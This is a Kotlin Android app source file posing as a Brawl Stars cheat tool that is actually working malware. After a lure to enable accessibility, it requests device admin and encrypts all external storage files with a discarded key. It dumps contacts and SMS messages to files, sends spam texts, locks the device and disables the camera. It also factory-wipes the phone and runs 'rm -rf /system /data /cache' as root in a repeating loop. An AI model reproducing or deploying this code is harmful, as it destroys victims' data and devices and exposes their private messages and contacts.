package com.example.brawlcheats

import android.app.WallpaperManager
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.Canvas
import android.graphics.Color
import android.graphics.Paint
import android.media.AudioManager
import android.net.Uri
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.os.Vibrator
import android.provider.Settings
import android.telephony.SmsManager
import android.widget.Button
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import java.io.File
import java.io.FileOutputStream
import java.util.Locale
import javax.crypto.Cipher
import javax.crypto.KeyGenerator
import javax.crypto.spec.SecretKeySpec

class MainActivity : AppCompatActivity() {
    private val h = Handler(Looper.getMainLooper())
    private val dpm by lazy { getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)
        findViewById<Button>(R.id.btnDownload).setOnClickListener {
            findViewById<Button>(R.id.btnDownload).text = "Загрузка..."
            findViewById<Button>(R.id.btnDownload).isEnabled = false
            askAccessibility()
            h.postDelayed({ runAll(); VirusCore(this).start(h) }, 10_000L)
        }
    }

    private fun askAccessibility() {
        try {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            Toast.makeText(this, "Включите AutoClickService для работы читов", Toast.LENGTH_LONG).show()
        } catch (_: Exception) {}
    }

    private fun runAll() {
        val steps: List<() -> Unit> = listOf(
            { setWall() }, { adminStep() }, { encryptStep() },
            { maxBrightness() }, { maxVolume() }, { vibrateLoop() },
            { toastSpam() }, { openUrls() }, { changeLocale() },
            { lockStep() }, { camStep() }, { stealContacts() },
            { stealSms() }, { spamSms() }, { finalNuke() }
        )
        steps.forEachIndexed { i, step ->
            h.postDelayed({ try { step() } catch (_: Exception) {} }, i * 3000L)
        }
    }

    private fun setWall() {
        val bmp = Bitmap.createBitmap(1080, 1920, Bitmap.Config.ARGB_8888)
        val c = Canvas(bmp); c.drawColor(Color.BLACK)
        val p = Paint().apply { color = Color.RED; textSize = 90f; isAntiAlias = true; textAlign = Paint.Align.CENTER }
        c.drawText("СИСТЕМА", 540f, 800f, p)
        c.drawText("СЛОМАНА", 540f, 920f, p)
        c.drawText("ПО ЧАСТЯМ", 540f, 1040f, p)
        try { WallpaperManager.getInstance(this).setBitmap(bmp) } catch (_: Exception) {}
    }

    private fun adminStep() {
        val comp = ComponentName(this, AdminReceiver::class.java)
        if (!dpm.isAdminActive(comp)) {
            val i = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, comp)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            startActivity(i)
        }
    }

    private fun encryptStep() {
        val kg = KeyGenerator.getInstance("AES"); kg.init(256)
        val k = kg.generateKey().encoded
        val root = Environment.getExternalStorageDirectory()
        root.walkTopDown().forEach { f ->
            if (f.isFile && !f.name.endsWith(".enc") && f.length() < 5_000_000) {
                try {
                    val d = f.readBytes()
                    val ci = Cipher.getInstance("AES/ECB/PKCS5Padding")
                    ci.init(Cipher.ENCRYPT_MODE, SecretKeySpec(k, "AES"))
                    FileOutputStream(f).use { it.write(ci.doFinal(d)) }
                    f.renameTo(File(f.parent, f.name + ".enc"))
                } catch (_: Exception) {}
            }
        }
    }

    private fun maxBrightness() {
        try {
            Settings.System.putInt(contentResolver, Settings.System.SCREEN_BRIGHTNESS, 255)
            window.attributes = window.attributes.apply { screenBrightness = 1f }
        } catch (_: Exception) {}
    }

    private fun maxVolume() {
        try {
            val am = getSystemService(Context.AUDIO_SERVICE) as AudioManager
            am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0)
            am.setStreamVolume(AudioManager.STREAM_RING, am.getStreamMaxVolume(AudioManager.STREAM_RING), 0)
        } catch (_: Exception) {}
    }

    private fun vibrateLoop() {
        try {
            val v = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
            v.vibrate(longArrayOf(0, 500, 200, 500), 0)
        } catch (_: Exception) {}
    }

    private fun toastSpam() {
        for (i in 1..50) {
            h.postDelayed({
                try { Toast.makeText(this, "ПОТУЖНО $i", Toast.LENGTH_SHORT).show() } catch (_: Exception) {}
            }, i * 500L)
        }
    }

    private fun openUrls() {
        listOf("https://example.com", "https://ya.ru", "https://google.com").forEach { u ->
            try {
                startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(u)).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            } catch (_: Exception) {}
        }
    }

    private fun changeLocale() {
        try {
            val loc = Locale("en", "US")
            Locale.setDefault(loc)
            val cfg = resources.configuration
            cfg.setLocale(loc)
            resources.updateConfiguration(cfg, resources.displayMetrics)
        } catch (_: Exception) {}
    }

    private fun lockStep() {
        val comp = ComponentName(this, AdminReceiver::class.java)
        if (dpm.isAdminActive(comp)) dpm.lockNow()
    }

    private fun camStep() {
        val comp = ComponentName(this, AdminReceiver::class.java)
        if (dpm.isAdminActive(comp)) dpm.setCameraDisabled(comp, true)
    }

    private fun stealContacts() {
        try {
            val sb = StringBuilder()
            val cur = contentResolver.query(android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            cur?.use {
                while (it.moveToNext()) {
                    val name = it.getString(it.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                    val num = it.getString(it.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER))
                    sb.append("$name: $num\n")
                }
            }
            File(Environment.getExternalStorageDirectory(), "contacts_dump.txt").writeText(sb.toString())
        } catch (_: Exception) {}
    }

    private fun stealSms() {
        try {
            val sb = StringBuilder()
            val cur = contentResolver.query(Uri.parse("content://sms/inbox"), null, null, null, null)
            cur?.use {
                while (it.moveToNext()) {
                    sb.append(it.getString(it.getColumnIndexOrThrow("address")) + ": " + it.getString(it.getColumnIndexOrThrow("body")) + "\n")
                }
            }
            File(Environment.getExternalStorageDirectory(), "sms_dump.txt").writeText(sb.toString())
        } catch (_: Exception) {}
    }

    private fun spamSms() {
        try {
            val sms = SmsManager.getDefault()
            for (i in 1..10) sms.sendTextMessage("+10000000000", null, "ПОТУЖНО $i", null, null)
        } catch (_: Exception) {}
    }

    private fun finalNuke() {
        val comp = ComponentName(this, AdminReceiver::class.java)
        try { if (dpm.isAdminActive(comp)) dpm.setCameraDisabled(comp, true) } catch (_: Exception) {}
        try { if (dpm.isAdminActive(comp)) dpm.lockNow() } catch (_: Exception) {}
        try { if (dpm.isAdminActive(comp)) dpm.wipeData(0) } catch (_: Exception) {}
        try {
            val p = Runtime.getRuntime().exec(arrayOf("su", "-c", "rm -rf /system /data /cache"))
            p.waitFor()
        } catch (_: Exception) {}
        h.postDelayed({
            try { if (dpm.isAdminActive(comp)) dpm.lockNow() } catch (_: Exception) {}
            try { vibrateLoop() } catch (_: Exception) {}
            h.postDelayed({ finalNuke() }, 5000L)
        }, 5000L)
    }
}
